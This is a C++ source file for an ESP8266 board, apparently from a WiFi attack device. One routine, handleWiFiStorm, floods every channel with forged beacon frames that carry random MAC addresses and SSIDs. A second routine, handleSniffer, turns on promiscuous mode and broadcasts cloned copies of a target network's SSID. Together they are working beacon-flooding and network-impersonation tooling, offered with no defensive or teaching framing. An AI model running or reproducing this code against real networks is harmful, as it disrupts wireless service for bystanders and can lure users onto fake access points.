#include <Arduino.h>
#include "wifistorm.h"
#include "SystemMode.h"
#include <ESP8266WiFi.h>

bool echoSnifferActive = false;
String echoSniferTargetSSID = "";
int targetChannel = 1;
bool chaosActive = false;
unsigned long chaosEndTime = 0;
unsigned long chaosLastReport = 0;

void handleWiFiStorm()
{
    if (!chaosActive)
    {
        currentMode = MODE_NORMAL;
        return;
    }

    if (millis() < chaosEndTime)
    {
        byte ch = random(1, 14);
        wifi_set_channel(ch);
        for (int i = 0; i < 16; i++)
            beaconPacket[i] = random(256);
        for (int i = 0; i < (int)ssid.length() && i < 32; i++)
            beaconPacket[38 + i] = (uint8_t)random(33, 126);

        for (int i = 0; i < 3; i++)
            wifi_send_pkt_freedom(beaconPacket, 57, 0);

        if (millis() - chaosLastReport > 1000)
        {
            chaosLastReport = millis();
            esp32Serial.println("CHAOS:Channel=" + String(ch));
        }
    }
    else
    {
        chaosActive = false;
        currentMode = MODE_NORMAL;
        esp32Serial.println("CHAOS:ENDED");
    }
}

void handleSniffer()
{
    if (!echoSnifferActive || echoSniferTargetSSID.isEmpty())
    {
        setPromiscuous(false);
        return;
    }
    setPromiscuous(true);

    static unsigned long lastSend = 0;
    if (millis() - lastSend >= 10)
    {
        lastSend = millis();
        wifi_set_channel(targetChannel);
        for (int i = 0; i < 20; i++)
            sendBeacon(echoSniferTargetSSID + "_" + String(i), i + 1);
    }
}